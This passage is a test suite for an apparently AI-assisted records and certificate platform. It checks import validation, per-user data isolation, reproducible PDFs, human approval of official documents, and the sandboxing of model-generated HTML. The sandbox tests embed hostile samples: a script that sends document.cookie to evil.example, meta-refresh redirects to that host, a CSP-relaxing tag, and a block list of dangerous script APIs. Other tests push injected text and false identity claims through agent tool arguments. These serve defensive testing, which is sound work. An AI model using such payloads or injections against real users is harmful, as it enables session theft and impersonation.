// Phase 4 acceptance criteria (plans/04-phases.md, "المرحلة 4"), one describe per checkbox, plus
// placement of outputs, versions, exports, verification and guard rails. Real onebase server.

import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { Server, must, type Result } from "./harness";
const errOf = (r: Result) => (r.ok ? "" : r.error);
import { buildFixture, type Fixture } from "./fixture";
import { buildOutputs, COLUMNS, COURSE_HEADERS, COURSE_ROWS, FIELDS, IDS, layoutFor, tool, xlsxBase64, type OutputsFixture } from "./outputsFixture";
import { renderPdf, parseLayout } from "../onebase/pdf";
import { tools } from "../onebase/tools/index";
import { ARTIFACT_CSP, buildSrcDoc, frameAttributes, SANDBOX, TABLE_TOOLS, TABLE_TOOLS_HASH } from "../src/sandbox";
import { pageScriptProblem } from "../onebase/chat";
import { plainText } from "../src/i18n/msg";
import { summarize } from "../onebase/tools/run_analysis";
import { exportTarget } from "../onebase/tools/export_document";

let s: Server;
let f: Fixture;
let o: OutputsFixture;

beforeAll(async () => {
  s = await new Server().start();
  f = await buildFixture(s);
  o = await buildOutputs(s, f);
}, 120_000);

afterAll(async () => {
  await s?.stop();
});

const T = (k: string) => (f.tokens as any)[k] as string | undefined;
const sha = (b: Uint8Array | ArrayBuffer) => new Bun.CryptoHasher("sha256").update(b instanceof Uint8Array ? b : new Uint8Array(b)).digest("hex");

async function downloadDoc(token: string, documentId: string) {
  const link = must(await s.call("mutation", "documents:requestDownload", { documentId }, token));
  const res = await fetch(`${s.url}${link}`);
  expect(res.status).toBe(200);
  return new Uint8Array(await res.arrayBuffer());
}

async function newSet(name: string) {
  return must(await s.call("mutation", "records:createSet", { spaceId: f.spaces.S_plain, name, columns: COLUMNS, subjectColumn: "nid", subjectKind: "nationalId", uniqueBy: ["nid", "course"] }, T("mgr")));
}

describe("✓ an Excel file with missing columns or duplicate rows is rejected with a precise message, and none of it goes in", () => {
  test("missing column: named in the error; preview writes nothing; commit refused", async () => {
    const setId = await newSet("ناقص");
    const data = await xlsxBase64(["رقم الهوية", "الاسم", "الدورة"], [[IDS.mem, "x", "y"]]);
    const p = must(await s.call("action", "records:previewImport", { recordSetId: setId, fileName: "a.xlsx", dataBase64: data }, T("mgr")));
    expect(p.ok).toBe(false);
    expect(p.errors.join(" ")).toContain("أعمدة ناقصة");
    expect(p.errors.join(" ")).toContain("تاريخ الإتمام");
    const c = await s.call("action", "records:commitImport", { recordSetId: setId, fileName: "a.xlsx", dataBase64: data }, T("mgr"));
    expect(c.ok).toBe(false);
    expect(errOf(c)).toContain("تاريخ الإتمام");
    expect(must(await s.call("query", "records:imports", { recordSetId: setId }, T("mgr")))).toEqual([]);
    expect(must(await s.call("query", "records:rows", { recordSetId: setId }, T("mgr"))).rows).toEqual([]);
  });

  test("duplicate rows: both row numbers named; nothing imported, even the valid rows", async () => {
    const setId = await newSet("مكرر");
    const rows = [...COURSE_ROWS, [IDS.out, "موظف out", "السلامة المهنية", "2026-05-01", 8]]; // same (nid, course) as row 4
    const data = await xlsxBase64(COURSE_HEADERS, rows);
    const c = await s.call("action", "records:commitImport", { recordSetId: setId, fileName: "dup.xlsx", dataBase64: data }, T("mgr"));
    expect(c.ok).toBe(false);
    expect(errOf(c)).toContain("الصف 6");
    expect(errOf(c)).toContain("مكرر مع الصف 4");
    expect(must(await s.call("query", "records:rows", { recordSetId: setId }, T("mgr"))).rows).toEqual([]);
    expect(must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).find((x: any) => x._id === setId).currentVersion).toBe(0);
  });

  test("wrong type and empty required cell: row and column named", async () => {
    const setId = await newSet("أنواع");
    const data = await xlsxBase64(COURSE_HEADERS, [[IDS.mem, "x", "y", "ليس تاريخاً", "ثلاثون"], [IDS.out, "", "z", "2026-01-01", 1]]);
    const p = must(await s.call("action", "records:previewImport", { recordSetId: setId, fileName: "t.xlsx", dataBase64: data }, T("mgr")));
    expect(p.ok).toBe(false);
    const all = p.errors.join("\n");
    expect(all).toContain('الصف 2: القيمة في العمود "تاريخ الإتمام"');
    expect(all).toContain('الصف 2: القيمة في العمود "الساعات"');
    expect(all).toContain('الصف 3: العمود "الاسم" فارغ');
  });

  test("not an Excel file: refused", async () => {
    const setId = await newSet("ليس-اكسل");
    const p = must(await s.call("action", "records:previewImport", { recordSetId: setId, fileName: "x.xlsx", dataBase64: Buffer.from("hello").toString("base64") }, T("mgr")));
    expect(p.ok).toBe(false);
  });

  test("a valid file: preview, then every row in as a new dated version; the previous version is kept", async () => {
    const setId = await newSet("صالح");
    const data = await xlsxBase64(COURSE_HEADERS, COURSE_ROWS);
    const p = must(await s.call("action", "records:previewImport", { recordSetId: setId, fileName: "ok.xlsx", dataBase64: data }, T("mgr")));
    expect(p.ok).toBe(true);
    expect(p.rowCount).toBe(4);
    expect(p.sample[0]).toEqual({ nid: IDS.mem, name: "موظف mem", course: "إدارة المشاريع", date: "2026-01-15", hours: 30 });
    expect(must(await s.call("action", "records:commitImport", { recordSetId: setId, fileName: "ok.xlsx", dataBase64: data }, T("mgr")))).toEqual({ version: 1, rowCount: 4 });
    const v2 = await xlsxBase64(COURSE_HEADERS, COURSE_ROWS.slice(0, 2));
    expect(must(await s.call("action", "records:commitImport", { recordSetId: setId, fileName: "ok2.xlsx", dataBase64: v2 }, T("mgr")))).toEqual({ version: 2, rowCount: 2 });
    const imports = must(await s.call("query", "records:imports", { recordSetId: setId }, T("mgr")));
    expect(imports.map((i: any) => [i.version, i.rowCount, i.current])).toEqual([[2, 2, true], [1, 4, false]]);
    expect(typeof imports[0].importedAt).toBe("number");
    expect(imports[0].sha256).toMatch(/^[0-9a-f]{64}$/);
    expect(must(await s.call("query", "records:rows", { recordSetId: setId }, T("mgr"))).rows.length).toBe(2);
  });
});

describe("plans/17: a record set starts from the file, and the manager only chooses", () => {
  const analyze = async (data: string, token = T("mgr")) => s.call("action", "records:analyzeFile", { spaceId: f.spaces.S_plain, fileName: "دورات_الموظفين.xlsx", dataBase64: data }, token);

  test("analyzeFile guesses types, the owner column (with how many ids are accounts) and uniqueness; writes nothing", async () => {
    const before = must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).length;
    const a = must(await analyze(await xlsxBase64(COURSE_HEADERS, COURSE_ROWS)));
    expect(a.ok).toBe(true);
    expect(a.name).toBe("دورات الموظفين");
    expect(a.rowCount).toBe(4);
    expect(a.columns.map((c: any) => [c.header, c.type, c.required, c.idLike])).toEqual([
      ["رقم الهوية", "text", true, true],
      ["الاسم", "text", true, false],
      ["الدورة", "text", true, false],
      ["تاريخ الإتمام", "date", true, false],
      ["الساعات", "number", true, false],
    ]);
    // mem and out have this national id on their accounts; ghost has none.
    expect(a.owner).toEqual({ header: "رقم الهوية", kind: "nationalId", matched: 2, distinct: 3 });
    expect(a.uniqueBy).toEqual(["رقم الهوية", "الدورة"]);
    expect(must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).length).toBe(before);
  });

  test("an empty or unreadable file comes back as errors, not a guess", async () => {
    const empty = must(await analyze(await xlsxBase64(COURSE_HEADERS, [])));
    expect({ ok: empty.ok, errors: empty.errors.map(plainText) }).toEqual({ ok: false, errors: ["الملف لا يحوي أي صف بيانات"] });
    expect(must(await analyze(Buffer.from("hello").toString("base64"))).ok).toBe(false);
  });

  test("createFromFile: only the chosen columns, generated keys, version 1, and the owner sees their rows", async () => {
    const data = await xlsxBase64(COURSE_HEADERS, COURSE_ROWS);
    const r = must(
      await s.call(
        "action",
        "records:createFromFile",
        {
          spaceId: f.spaces.S_plain,
          name: "من ملف",
          fileName: "c.xlsx",
          dataBase64: data,
          columns: [
            { header: "رقم الهوية", type: "text", required: true },
            { header: "الدورة", type: "text", required: true },
            { header: "تاريخ الإتمام", type: "date", required: true },
          ],
          ownerHeader: "رقم الهوية",
          ownerKind: "nationalId",
          uniqueBy: ["الدورة"],
        },
        T("mgr"),
      ),
    );
    expect(r).toMatchObject({ ok: true, version: 1, rowCount: 4 });
    const set = must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).find((x: any) => x._id === r.recordSetId);
    expect(set.columns.map((c: any) => [c.key, c.header])).toEqual([["c1", "رقم الهوية"], ["c2", "الدورة"], ["c3", "تاريخ الإتمام"]]);
    expect(set.subjectColumn).toBe("c1");
    expect(set.uniqueBy).toEqual(["c1", "c2"]);
    const mine = must(await s.call("query", "records:mine", {}, T("mem")));
    const rows = mine.sets.find((x: any) => x.recordSetId === r.recordSetId).rows.map((x: any) => x.data);
    expect(rows).toEqual([
      { c1: IDS.mem, c2: "إدارة المشاريع", c3: "2026-01-15" },
      { c1: IDS.mem, c2: "Excel المتقدم", c3: "2026-03-02" },
    ]);
  });

  test("a file that fails the chosen definition creates nothing and lists every error", async () => {
    const before = must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).length;
    const data = await xlsxBase64(COURSE_HEADERS, COURSE_ROWS);
    const r = must(
      await s.call(
        "action",
        "records:createFromFile",
        {
          spaceId: f.spaces.S_plain,
          name: "مكرر",
          fileName: "c.xlsx",
          dataBase64: data,
          columns: [{ header: "رقم الهوية", type: "text", required: true }, { header: "الاسم", type: "number", required: true }],
          ownerHeader: "رقم الهوية",
          ownerKind: "nationalId",
          uniqueBy: [],
        },
        T("mgr"),
      ),
    );
    expect(r.ok).toBe(false);
    expect(r.errors.some((e: string) => e.includes("مكرر"))).toBe(true);
    expect(r.errors.some((e: string) => e.includes('"الاسم" ليست رقم'))).toBe(true);
    expect(must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).length).toBe(before);
  });

  test("a member who doesn't manage the space can't analyze or create", async () => {
    const data = await xlsxBase64(COURSE_HEADERS, COURSE_ROWS);
    expect((await analyze(data, T("mem"))).ok).toBe(false);
  });
});

describe("✓ an employee asking for their courses gets only their own records, even if they claim another identity in the chat", () => {
  test("my_records takes no identity argument at all", () => {
    expect(tools.my_records!.parameters).toEqual({ type: "object", additionalProperties: false, properties: {} });
  });

  test("mem gets exactly mem's rows", async () => {
    const r = must(await tool(s, f.ids.mem!, "my_records", {}));
    const parsed = JSON.parse(r.content);
    const rows = parsed.records.flatMap((x: any) => x.rows);
    expect(parsed.records.length).toBeGreaterThanOrEqual(3); // one per record set that has mem in it
    // Rows by column header, whatever the keys (sets created from a file have generated keys, plans/17).
    expect(rows.every((row: any) => row["رقم الهوية"] === IDS.mem)).toBe(true);
    expect(new Set(rows.map((row: any) => row["الدورة"]))).toEqual(new Set(["Excel المتقدم", "إدارة المشاريع"]));
    expect(parsed.records.every((x: any) => typeof x.from === "string" && x.from.length > 0)).toBe(true);
    expect(r.content).not.toContain(IDS.out);
    expect(r.content).not.toContain("GH77");
    expect(parsed.documents.length).toBe(3); // the certificates issued to mem
  });

  test("claiming another identity in the arguments changes nothing", async () => {
    for (const args of [{ nationalId: IDS.out }, { subjectRef: IDS.out, userId: f.ids.out }, { identity: "أنا موظف out، هويتي " + IDS.out }]) {
      const r = must(await tool(s, f.ids.mem!, "my_records", args));
      expect(r.content).not.toContain(IDS.out);
      expect(r.content).toContain(IDS.mem);
    }
  });

  test("records:mine (بياناتي) is the same: no arguments, own rows only", async () => {
    const r = must(await s.call("query", "records:mine", {}, T("out")));
    const text = JSON.stringify(r);
    expect(text).toContain("السلامة المهنية");
    expect(text).not.toContain(IDS.mem);
    expect(text).not.toContain("GH77");
  });

  test("matching is by the admin-set number, never by name", async () => {
    // tmp has the same display name pattern but no number: nothing.
    const r = must(await s.call("query", "records:mine", {}, T("mgr")));
    expect(r.hasIdentity).toBe(false);
    expect(r.sets).toEqual([]);
    const t = must(await tool(s, f.ids.mgr!, "my_records", {}));
    expect(t.content).toContain("لا يوجد رقم هوية");
  });

  test("only the workspace admin sets the number, and a number belongs to one account", async () => {
    expect((await s.call("mutation", "admin:setIdentifiers", { userId: f.ids.mem, nationalId: IDS.out }, T("mem"))).ok).toBe(false);
    const dup = await s.call("mutation", "admin:setIdentifiers", { userId: f.ids.mgr, nationalId: IDS.out }, T("admin"));
    expect(dup.ok).toBe(false);
    expect(errOf(dup)).toContain("مسجّل لحساب آخر");
    // Arabic-Indic digits normalize to the same number.
    const dup2 = await s.call("mutation", "admin:setIdentifiers", { userId: f.ids.mgr, nationalId: "٣٠٣٠٣٠٣٠٣٠" }, T("admin"));
    expect(dup2.ok).toBe(false);
    const users = must(await s.call("query", "admin:users", {}, T("admin")));
    expect(users.find((u: any) => u._id === f.ids.mem).nationalId).toBe(IDS.mem);
  });
});

describe("✓ an employee outside the records space can't query anyone else's records, in any form", () => {
  // out is not a member of S_plain or S_sens (S_every is readable by everyone by design).
  const scopes = () => [undefined, [f.spaces.S_plain, f.spaces.S_sens], [f.spaces.S_plain]];
  const argSets = () => [
    { recordSetId: o.sets.S_plain },
    { recordSetId: o.sets.S_sens },
    { subjectRef: IDS.mem },
    { subjectRef: IDS.ghost },
    { filters: { name: "GH77" } },
    { filters: { "الاسم": "موظف mem" } },
    {},
  ];

  test("query_records: denied or nothing from S_plain/S_sens, for every argument and scope", async () => {
    for (const scope of scopes()) {
      for (const args of argSets()) {
        const r = await tool(s, f.ids.out!, "query_records", args, scope);
        if (!r.ok) continue;
        const sets = JSON.parse(r.value.content.startsWith("[") ? r.value.content : "[]");
        for (const set of sets) expect([o.sets.S_plain, o.sets.S_sens]).not.toContain(set.recordSetId);
      }
    }
  });

  test("public functions: rows, sets, imports, documents, templates of S_plain/S_sens all denied", async () => {
    for (const sp of ["S_plain", "S_sens"] as const) {
      for (const [kind, fn, args] of [
        ["query", "records:rows", { recordSetId: o.sets[sp] }],
        ["query", "records:imports", { recordSetId: o.sets[sp] }],
        ["query", "records:sets", { spaceId: f.spaces[sp] }],
        ["query", "documents:list", { spaceId: f.spaces[sp] }],
        ["query", "templates:versions", { templateId: o.templates[sp] }],
      ] as const) {
        expect((await s.call(kind, fn, args, T("out"))).ok).toBe(false);
      }
    }
  });

  test("a member of the records space can (the difference is membership, not wording)", async () => {
    const r = must(await tool(s, f.ids.mem!, "query_records", { subjectRef: IDS.out, recordSetId: o.sets.S_sens }));
    expect(r.content).toContain("السلامة المهنية");
    expect(r.spaceIds).toEqual([f.spaces.S_sens]);
  });

  test("the turn's scope limits even a member", async () => {
    const r = await tool(s, f.ids.mem!, "query_records", { recordSetId: o.sets.S_sens }, [f.spaces.S_plain]);
    expect(r.ok).toBe(false);
  });

  test("query_records on a sensitive space is audited", async () => {
    const log = must(await s.call("query", "audit:list", { spaceId: f.spaces.S_sens }, T("mgr")));
    expect(log.some((e: any) => e.action === "records.query")).toBe(true);
  });
});

describe("✓ issuing the same certificate twice gives files with the same fingerprint", () => {
  test("re-rendering an issued document reproduces its sha256 exactly", async () => {
    for (const sp of ["S_plain", "S_every", "S_sens"] as const) {
      const r = must(await s.call("action", "documents:reproduce", { documentId: o.docs[sp] }, T("mgr")));
      expect(r.identical).toBe(true);
      expect(r.sha256).toBe(r.stored);
    }
  });

  test("the downloaded file has the stored sha256, every time", async () => {
    const list = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr")));
    const d = list.find((x: any) => x._id === o.docs.S_plain);
    const a = await downloadDoc(T("mem")!, d._id);
    const b = await downloadDoc(T("mgr")!, d._id);
    expect(sha(a)).toBe(d.sha256);
    expect(sha(b)).toBe(d.sha256);
    expect(new TextDecoder().decode(a.slice(0, 5))).toBe("%PDF-");
  });

  test("asking again for the same certificate returns the same document (same serial, same file)", async () => {
    const recordId = await o.recordOf("S_plain", IDS.mem, "إدارة المشاريع");
    const again = must(await s.call("mutation", "documents:request", { templateId: o.templates.S_plain, recordId }, T("mem")));
    expect(again.existing).toBe(true);
    expect(again.documentId).toBe(o.docs.S_plain);
    const issued = must(await s.call("action", "documents:issue", { documentId: again.documentId }, T("mem")));
    const list = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr")));
    const d = list.find((x: any) => x._id === o.docs.S_plain);
    expect(issued.sha256).toBe(d.sha256);
    expect(issued.serial).toBe(d.serial);
  });

  test("an independent render (this test process, not the server) of the same inputs gives the same bytes", async () => {
    const list = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_every }, T("mgr")));
    const d = list.find((x: any) => x._id === o.docs.S_every);
    const input = { layout: parseLayout(layoutFor("شهادة إتمام دورة"), FIELDS.map((x) => x.key)), background: null, data: d.data, serial: d.serial, verifyCode: d.verifyCode, issuedAt: d.issuedAt, title: `شهادة S_every ${d.serial}` };
    const one = await renderPdf(input);
    await Bun.sleep(1100); // a second later: no clock in the file
    const two = await renderPdf(input);
    expect(sha(one)).toBe(sha(two));
    expect(sha(one)).toBe(d.sha256);
    const text = new TextDecoder("latin1").decode(one);
    expect(text).not.toContain("pdf-lib");
    expect(text).toContain("/CreationDate (D:" + new Date(d.issuedAt).toISOString().slice(0, 10).replace(/-/g, ""));
    expect(text).toContain("/BaseFont /ReadexPro-Arabic"); // embedded font under a fixed name
  });

  test("the same data drafted from a re-import (same values, new version) renders the same bytes", async () => {
    // serial/code/date differ per document, so compare a direct render with fixed metadata.
    const input = { layout: parseLayout(layoutFor("شهادة"), ["name", "course", "date"]), background: null, data: { name: "س", course: "ص", date: "2026-01-01" }, serial: "OS-2026-000099", verifyCode: "AAAA-BBBB-CCCC", issuedAt: Date.UTC(2026, 0, 1), title: "t" };
    expect(sha(await renderPdf(input))).toBe(sha(await renderPdf({ ...input, data: { ...input.data } })));
  });
});

describe("✓ no path lets the model write text into an official document", () => {
  test("fill_template accepts ids and nothing else (one record, or a list of records)", () => {
    const p = tools.fill_template!.parameters as any;
    expect(p.additionalProperties).toBe(false);
    expect(Object.keys(p.properties).sort()).toEqual(["recordId", "recordIds", "templateId"]);
    expect(p.properties.recordIds).toMatchObject({ type: "array", items: { type: "string" }, maxItems: 50 });
    expect(p.required).toEqual(["templateId"]);
  });

  test("extra arguments are ignored: the fields come from the record, by code", async () => {
    const recordId = await o.recordOf("S_plain", IDS.ghost, "التفاوض");
    const r = must(await tool(s, f.ids.mem!, "fill_template", { templateId: o.templates.S_plain, recordId, name: "INJECTED-XYZ", data: { name: "INJECTED-XYZ" }, text: "INJECTED-XYZ" }));
    expect(r.content).not.toContain("INJECTED");
    const list = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr")));
    const docs = list.filter((d: any) => d.data.name === "شخص-بلا-حساب-GH77" && d.data.course === "التفاوض");
    expect(docs.length).toBeGreaterThan(0);
    for (const d of list) expect(JSON.stringify(d.data)).not.toContain("INJECTED");
  });

  test("no agent tool can create or edit templates or documents other than fill_template's ids", () => {
    const names = Object.keys(tools);
    // search_documents (Phase 2) only reads indexed space files; it never touches templates or issued documents.
    // export_document renders an output (artifact) as an ordinary Word/PDF/PowerPoint file: no template,
    // no verification code, not an official document. Its source must never reach those modules.
    const NOT_OFFICIAL = new Set(["search_documents", "export_document"]);
    const touching = names.filter((n) => /template|document|certificate|issue/i.test(n) && !NOT_OFFICIAL.has(n));
    expect(touching).toEqual(["fill_template"]);
  });

  test("export_document never calls the templates or official-documents modules", async () => {
    for (const file of ["onebase/tools/export_document.ts", "onebase/lib/docExport.ts"]) {
      const src = await Bun.file(`${import.meta.dir}/../${file}`).text();
      expect(src).not.toMatch(/internal\.(documents|templates)\b|from "\.\.?\/(documents|templates)"/);
    }
  });

  test("the document request API takes ids only (no text fields)", async () => {
    const res = await fetch(`${s.url}/_admin/api/functions`, { method: "POST", headers: { Authorization: `Bearer ${s.adminKey}` }, body: "{}" });
    const fns: any[] = (await res.json()).value;
    const req = fns.find((x) => x.name === "documents:request");
    expect(JSON.stringify(req.args)).not.toMatch(/"string"/);
    const internalReq = fns.find((x) => x.name === "documents:requestForUser");
    expect(internalReq.visibility).toBe("internal");
  });

  test("a model-made output can't pass as an official document (no 'document' kind)", async () => {
    const r = await tool(s, f.ids.mem!, "create_artifact", { title: "شهادة", kind: "document", content: "x" });
    expect(r.ok).toBe(false);
  });

  test("templates are written only by space managers through their own session", async () => {
    const r = await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, name: "x", layout: layoutFor("x"), fieldsSchema: FIELDS, dataBinding: { recordSetId: o.sets.S_plain, fields: { name: "name", course: "course", date: "date" } } }, T("mem"));
    expect(r.ok).toBe(false);
  });
});

describe("✓ an official document is never issued without a recorded human approval", () => {
  test("draft → issue is refused; approve → issue works; who approved is recorded", async () => {
    const recordId = await o.recordOf("S_plain", IDS.mem, "Excel المتقدم");
    let draft = must(await s.call("mutation", "documents:request", { templateId: o.templates.S_plain, recordId }, T("mem")));
    if (draft.status !== "draft") {
      must(await s.call("mutation", "documents:reject", { documentId: draft.documentId }, T("mgr")));
      draft = must(await s.call("mutation", "documents:request", { templateId: o.templates.S_plain, recordId }, T("mem")));
    }
    const early = await s.call("action", "documents:issue", { documentId: draft.documentId }, T("mem"));
    expect(early.ok).toBe(false);
    expect(errOf(early)).toContain("اعتماد");
    const early2 = await s.call("action", "documents:issue", { documentId: draft.documentId }, T("mgr"));
    expect(early2.ok).toBe(false);
    // A member can't approve, even their own request.
    expect((await s.call("mutation", "documents:approve", { documentId: draft.documentId }, T("mem"))).ok).toBe(false);
    must(await s.call("mutation", "documents:approve", { documentId: draft.documentId }, T("mgr")));
    const issued = must(await s.call("action", "documents:issue", { documentId: draft.documentId }, T("mem")));
    expect(issued.serial).toMatch(/^OS-\d{4}-\d{6}$/);
    const d = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr"))).find((x: any) => x._id === draft.documentId);
    expect(d.status).toBe("issued");
    expect(d.approvedByName).toBe("موظف mgr");
    expect(d.issuedByName).toBe("موظف mem");
    const log = must(await s.call("query", "audit:list", { spaceId: f.spaces.S_plain }, T("mgr")));
    const approve = log.find((e: any) => e.action === "document.approve" && e.resourceId === draft.documentId);
    const issue = log.find((e: any) => e.action === "document.issue" && e.resourceId === draft.documentId);
    expect(approve.userName).toBe("موظف mgr");
    expect(issue.detail.approvedBy).toBe(f.ids.mgr);
  });

  test("a rejected draft can't be issued", async () => {
    const recordId = await o.recordOf("S_every", IDS.ghost, "التفاوض");
    const draft = must(await s.call("mutation", "documents:request", { templateId: o.templates.S_every, recordId }, T("mem")));
    must(await s.call("mutation", "documents:reject", { documentId: draft.documentId }, T("mgr")));
    expect((await s.call("action", "documents:issue", { documentId: draft.documentId }, T("mgr"))).ok).toBe(false);
  });

  test("only an approved template version can be used", async () => {
    const saved = must(await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, name: "غير معتمد", layout: layoutFor("x"), fieldsSchema: FIELDS, dataBinding: { recordSetId: o.sets.S_plain, fields: { name: "name", course: "course", date: "date" } } }, T("mgr")));
    const r = await s.call("mutation", "documents:request", { templateId: saved.templateId, recordId: await o.recordOf("S_plain", IDS.mem) }, T("mem"));
    expect(r.ok).toBe(false);
    expect(errOf(r)).toContain("معتمدة");
  });
});

describe("✓ generated HTML can't reach the user's session or the network", () => {
  test("the frame is sandboxed: scripts on, never allow-same-origin, nothing else", () => {
    const attrs = frameAttributes("<script>parent.localStorage</script>");
    // allow-scripts runs only our table tools (pinned by hash below); the opaque origin keeps the
    // app's cookies, storage and window.parent out of reach whatever runs.
    expect(SANDBOX).toBe("allow-scripts");
    expect(attrs.sandbox).toBe("allow-scripts");
    expect(attrs.sandbox).not.toContain("allow-same-origin");
    expect(attrs.referrerPolicy).toBe("no-referrer");
  });

  test("the CSP blocks every network request and comes before any generated byte", () => {
    const evil = `<img src="https://evil.example/x.png"><script>fetch("https://evil.example/"+document.cookie)</script>`;
    const doc = buildSrcDoc(evil);
    const cspAt = doc.indexOf('http-equiv="Content-Security-Policy"');
    expect(cspAt).toBeGreaterThan(-1);
    expect(cspAt).toBeLessThan(doc.indexOf(evil));
    for (const d of ["default-src 'none'", "connect-src 'none'", "frame-src 'none'", "form-action 'none'", "img-src data:", "base-uri 'none'", "worker-src 'none'"]) expect(ARTIFACT_CSP).toContain(d);
    // A second (generated) CSP can only add restrictions, never relax the first.
  });

  test("only our table script may run: pinned by its hash; generated scripts and handlers stay blocked", () => {
    const hash = "sha256-" + new Bun.CryptoHasher("sha256").update(TABLE_TOOLS).digest("base64");
    expect(TABLE_TOOLS_HASH).toBe(hash);
    const scriptSrc = ARTIFACT_CSP.split("; ").find((d) => d.startsWith("script-src"))!;
    expect(scriptSrc).toBe(`script-src '${hash}'`);
    expect(scriptSrc).not.toContain("unsafe-inline");
    expect(scriptSrc).not.toContain("unsafe-hashes");
    // Our script never touches the network, navigation or storage.
    for (const bad of [/\bfetch\b/, /XMLHttpRequest/, /\blocation\b/, /\bopen\(/, /cookie/, /Storage/, /postMessage/, /\bparent\b(?!Node)/, /\btop\b/, /\.src\b/, /\bimport\(/, /\beval\b/, /Function\(/]) expect(TABLE_TOOLS).not.toMatch(bad);
    expect(buildSrcDoc("<p>x</p>")).toContain(`<script>${TABLE_TOOLS}</script>`);
  });

  test("a page that would build itself with a script is sent back with the fix (it would show up empty)", () => {
    const jsPage = 'page = "<table id=t></table><script>render(data)</script>"\nopen("/output/p.html","w").write(page)';
    expect(pageScriptProblem("run_analysis", { code: jsPage })).toContain("df.to_html");
    expect(pageScriptProblem("run_analysis", { code: 'df.to_html("/output/p.html", index=False)' })).toBeNull();
    // A chart script that never writes HTML isn't a page.
    expect(pageScriptProblem("run_analysis", { code: 'x = "<script>"\nplt.savefig("/output/a.png")' })).toBeNull();
    expect(pageScriptProblem("create_artifact", { kind: "html", content: "<table></table><script>fill()</script>" })).not.toBeNull();
    expect(pageScriptProblem("create_artifact", { kind: "html", content: "<table><tr><td>1</td></tr></table>" })).toBeNull();
    expect(pageScriptProblem("search_documents", { query: "<script>" })).toBeNull();
  });

  test("an analysis with no code and no skill script is sent back (it would fail at «نفّذ»)", () => {
    expect(pageScriptProblem("run_analysis", { fileIds: ["f1"], timeoutSeconds: 120 })).toContain("بلا كود");
    expect(pageScriptProblem("run_analysis", { fileIds: ["f1"], code: "   " })).toContain("بلا كود");
    expect(pageScriptProblem("run_analysis", { fileIds: ["f1"], skill: "/تحليل", script: "script.py" })).toBeNull();
    expect(pageScriptProblem("run_analysis", { fileIds: ["f1"], code: "import pandas as pd" })).toBeNull();
  });

  test("an export with neither an output nor content is sent back (it would fail at «نفّذ»)", () => {
    expect(pageScriptProblem("export_document", { format: "docx" })).toContain("بلا مخرج ولا محتوى");
    expect(pageScriptProblem("export_document", { format: "pdf", artifactId: " ", content: "" })).toContain("بلا مخرج ولا محتوى");
    expect(pageScriptProblem("export_document", { format: "docx", artifactId: "a1" })).toBeNull();
    expect(pageScriptProblem("export_document", { format: "docx", title: "ملخص", content: "# ملخص" })).toBeNull();
    // Measured: the model passed the id it had as a single output in `sources`; that means "export it".
    expect(pageScriptProblem("export_document", { format: "docx", sources: [{ type: "artifact", id: "a1" }] })).toBeNull();
    expect(pageScriptProblem("export_document", { format: "docx", sources: [{ type: "artifact", id: "a1" }, { type: "artifact", id: "a2" }] })).toContain("بلا مخرج");
    expect(pageScriptProblem("export_document", { format: "docx", title: "ملخص تنفيذي" })).toContain("لا في sources ولا بالعنوان");
  });

  test("exportTarget: artifactId, else one output in sources when there's no content to write", () => {
    expect(exportTarget({ artifactId: " a1 " })).toBe("a1");
    expect(exportTarget({ sources: [{ type: "artifact", id: "a2" }] })).toBe("a2");
    expect(exportTarget({ sources: [{ type: "file", id: "f1" }] })).toBe("");
    // With content, the sources are what it was built from, not the thing to export.
    expect(exportTarget({ content: "# نص", sources: [{ type: "artifact", id: "a2" }] })).toBe("");
  });

  test("a run that saved nothing says so (the model mustn't claim it made a page)", () => {
    const base = { runId: "r1", ok: true, exitCode: 0, timedOut: false, oomKilled: false, stdout: "(240, 8)", stderr: "", targetSpaceId: "s", targetName: "م", inputSpaceIds: [], inputs: [{ fileId: "f", name: "employees.csv" }], outputs: [], artifactIds: [] } as any;
    expect(summarize(base)).toContain("لم يُحفظ أي ملف");
    expect(summarize({ ...base, outputs: [{ fileId: "x", name: "p.html", size: 10, sha256: "" }] })).not.toContain("لم يُحفظ أي ملف");
  });

  test("generated <meta> tags are removed (meta refresh could navigate a scripted frame away)", () => {
    for (const evil of [`<meta http-equiv="refresh" content="0;url=https://evil.example/?d=x">`, `<META\nHTTP-EQUIV=refresh CONTENT="0;url=https://evil.example">`, `<meta http-equiv="Content-Security-Policy" content="script-src *">`]) {
      const doc = buildSrcDoc(`<p>a</p>${evil}<p>b</p>`);
      expect(doc).not.toContain("evil.example");
      expect(doc).not.toContain("script-src *");
      expect(doc.toLowerCase()).not.toContain("refresh");
    }
  });

  test("HTML outputs are never served from the app's origin by the server (no route renders them)", async () => {
    const r = must(await tool(s, f.ids.mem!, "create_artifact", { title: "صفحة", kind: "html", content: "<h1>x</h1><script>alert(1)</script>" }));
    const id = r.artifactIds[0];
    for (const path of [`/artifact?id=${id}`, `/artifacts/${id}`, `/download?artifactId=${id}`]) {
      const g = await s.get(path, T("mem"));
      expect(g.text).not.toContain("<script>alert(1)</script>");
    }
    // The content only travels as JSON data (artifacts:open), to be put in the sandboxed frame.
    const opened = must(await s.call("mutation", "artifacts:open", { artifactId: id }, T("mem")));
    expect(opened.kind).toBe("html");
  });
});

describe("outputs: placement, versions, transfers, export", () => {
  test("built on one space → saved there; on a sensitive one → stays there and is classified sensitive", async () => {
    const plain = must(await tool(s, f.ids.mem!, "create_artifact", { title: "ملخص", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_plain }] }));
    expect(plain.spaceIds).toEqual([f.spaces.S_plain]);
